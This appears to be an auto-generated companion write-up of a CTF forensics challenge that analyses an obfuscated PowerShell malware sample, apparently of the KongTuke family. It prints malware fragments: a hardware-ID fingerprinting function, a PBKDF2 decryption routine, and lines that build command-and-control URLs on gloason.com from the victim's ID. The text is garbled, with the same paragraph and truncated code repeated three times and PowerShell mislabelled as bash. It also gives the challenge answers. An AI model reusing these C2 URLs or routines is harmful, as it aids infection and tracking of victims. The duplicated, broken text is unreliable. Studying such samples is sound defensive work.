# OmniCTF 2026 Quals - Miletus Write-Up - Forensics

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-79D3453AE8E8AC95`
> Repository: CyberCoder-bit/OmniCTF-2026-Quals-Writeups
> Original path: forensics/Miletus/Miletus.md
> Source: https://github.com/CyberCoder-bit/OmniCTF-2026-Quals-Writeups/blob/1f0eeda09dcb3497edb456b710fb264ef4d42cec/forensics/Miletus/Miletus.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `malware_analysis`
**Platform:** Unknown
**Difficulty:** 

## Description

Q1 = https://gloason.com/white/lrau20bdzx/ Q2 = SerialNumber Q3 = PKCS7 Q4 = PBKDF2_HMAC-SHA256 Q5 = 8 Q6 = KongTuke Combining them gives <REDACTED_FLAG>.

## Concept

Q1 = https://gloason.com/white/lrau20bdzx/ Q2 = SerialNumber Q3 = PKCS7 Q4 = PBKDF2_HMAC-SHA256 Q5 = 8 Q6 = KongTuke Combining them gives <REDACTED_FLAG>.

## Objective

Reproduce the documented solution for OmniCTF 2026 Quals - Miletus Write-Up - Forensics and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Deobfuscation
- Deobfuscation (command 2)
- Deobfuscation (command 3)

## Tools

python, file

## Phases

### analysis: Deobfuscation

This is some obfuscated code. Step 1 is to deobfuscate it. I wrote solve.py and a helper file named ps_deobf.py to deobfuscate the code. To use it call: Question 1: What is the URL where the scripts are invoked, including the password present in the script? First, we check the file for URL-like text, and we find: $valUrl='https://gloason.com/white/lrau20bdzx/' + $hwid; $httpUri='https://gloason.com/white/0barysbi8b07/' + $hwid; So there are 2 potential URLs: https://gloason.com/white/lrau20bdzx/

```bash
python3 solve.py virus.ps1
cat virus.ps1.stage2.formatted.ps1
```

**Expected:** function Get-HWID{
    $fso=New-Object -Com "Scripting.FileSystemObject";
    $SerialNumber=$fso.GetDrive("c:\").SerialNumber;
    $SerialNumber="{0:X}" -f $SerialNumber;
    $SerialNumber=[convert]::toint64($SerialNumber,16);
    return $SerialNumber
};
function Get-ValuePlain{
    param([string]$Url,[string]$Pass);
    function B64([string]$s){
        [Convert]::FromBase64String($s)
    };
    function B([string]$s){
        [Text.Encoding]::UTF8.GetBytes($s)
    };
    function ConstEq([byte[]]$a,[byte[]]$b){
        if($a -eq $null -or $b -eq $null -or $a.Length -ne $b.Length){
            return $false
        };
        $x=0;
        for($i=0;$i -lt $a.Length;$i++){
            $x=$x -bor ($a[$i] -bxor $b[$i])
        };
        return ($x -eq 0)
    };
    function PBKDF2SHA256([byte[]]$pwd,[byte[]]$salt,[int]$iter,[int]$len){
        $h=32;
        $blocks=[int][math]::Ceiling($len/$h);
        $out=New-Object byte[] ($blocks*$h);
        $off=0;
        for($blk=1;$blk -le $b
...
$u=$hmac.ComputeHash($buf);
$t=New-Object byte[] $h;
[Array]::Copy($u,$t,$h);
for($i=2;$i -le $iter;$i++){
  $u=$hmac.ComputeHash($u);
  for($j=0;$j -lt $h;$j++){
    $t[$j]=$t[$j] -bxor $u[$j]

### analysis: Deobfuscation (command 2)

This is some obfuscated code. Step 1 is to deobfuscate it. I wrote solve.py and a helper file named ps_deobf.py to deobfuscate the code. To use it call: Question 1: What is the URL where the scripts are invoked, including the password present in the script? First, we check the file for URL-like text, and we find: $valUrl='https://gloason.com/white/lrau20bdzx/' + $hwid; $httpUri='https://gloason.com/white/0barysbi8b07/' + $hwid; So there are 2 potential URLs: https://gloason.com/white/lrau20bdzx/

```bash
$plain = Get-ValuePlain -Url $valUrl -Pass $pass
```

**Expected:** function Get-HWID{
    $fso=New-Object -Com "Scripting.FileSystemObject";
    $SerialNumber=$fso.GetDrive("c:\").SerialNumber;
    $SerialNumber="{0:X}" -f $SerialNumber;
    $SerialNumber=[convert]::toint64($SerialNumber,16);
    return $SerialNumber
};
function Get-ValuePlain{
    param([string]$Url,[string]$Pass);
    function B64([string]$s){
        [Convert]::FromBase64String($s)
    };
    function B([string]$s){
        [Text.Encoding]::UTF8.GetBytes($s)
    };
    function ConstEq([byte[]]$a,[byte[]]$b){
        if($a -eq $null -or $b -eq $null -or $a.Length -ne $b.Length){
            return $false
        };
        $x=0;
        for($i=0;$i -lt $a.Length;$i++){
            $x=$x -bor ($a[$i] -bxor $b[$i])
        };
        return ($x -eq 0)
    };
    function PBKDF2SHA256([byte[]]$pwd,[byte[]]$salt,[int]$iter,[int]$len){
        $h=32;
        $blocks=[int][math]::Ceiling($len/$h);
        $out=New-Object byte[] ($blocks*$h);
        $off=0;
        for($blk=1;$blk -le $b
...
$u=$hmac.ComputeHash($buf);
$t=New-Object byte[] $h;
[Array]::Copy($u,$t,$h);
for($i=2;$i -le $iter;$i++){
  $u=$hmac.ComputeHash($u);
  for($j=0;$j -lt $h;$j++){
    $t[$j]=$t[$j] -bxor $u[$j]

### analysis: Deobfuscation (command 3)

This is some obfuscated code. Step 1 is to deobfuscate it. I wrote solve.py and a helper file named ps_deobf.py to deobfuscate the code. To use it call: Question 1: What is the URL where the scripts are invoked, including the password present in the script? First, we check the file for URL-like text, and we find: $valUrl='https://gloason.com/white/lrau20bdzx/' + $hwid; $httpUri='https://gloason.com/white/0barysbi8b07/' + $hwid; So there are 2 potential URLs: https://gloason.com/white/lrau20bdzx/

```bash
$valUrl='https://gloason.com/white/lrau20bdzx/' + $hwid;
```

**Expected:** function Get-HWID{
    $fso=New-Object -Com "Scripting.FileSystemObject";
    $SerialNumber=$fso.GetDrive("c:\").SerialNumber;
    $SerialNumber="{0:X}" -f $SerialNumber;
    $SerialNumber=[convert]::toint64($SerialNumber,16);
    return $SerialNumber
};
function Get-ValuePlain{
    param([string]$Url,[string]$Pass);
    function B64([string]$s){
        [Convert]::FromBase64String($s)
    };
    function B([string]$s){
        [Text.Encoding]::UTF8.GetBytes($s)
    };
    function ConstEq([byte[]]$a,[byte[]]$b){
        if($a -eq $null -or $b -eq $null -or $a.Length -ne $b.Length){
            return $false
        };
        $x=0;
        for($i=0;$i -lt $a.Length;$i++){
            $x=$x -bor ($a[$i] -bxor $b[$i])
        };
        return ($x -eq 0)
    };
    function PBKDF2SHA256([byte[]]$pwd,[byte[]]$salt,[int]$iter,[int]$len){
        $h=32;
        $blocks=[int][math]::Ceiling($len/$h);
        $out=New-Object byte[] ($blocks*$h);
        $off=0;
        for($blk=1;$blk -le $b
...
$u=$hmac.ComputeHash($buf);
$t=New-Object byte[] $h;
[Array]::Copy($u,$t,$h);
for($i=2;$i -le $iter;$i++){
  $u=$hmac.ComputeHash($u);
  for($j=0;$j -lt $h;$j++){
    $t[$j]=$t[$j] -bxor $u[$j]

## Source

- Repository: `CyberCoder-bit/OmniCTF-2026-Quals-Writeups`
- Path: `forensics/Miletus/Miletus.md`
- Commit: `1f0eeda09dcb3497edb456b710fb264ef4d42cec`
- URL: https://github.com/CyberCoder-bit/OmniCTF-2026-Quals-Writeups/blob/1f0eeda09dcb3497edb456b710fb264ef4d42cec/forensics/Miletus/Miletus.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
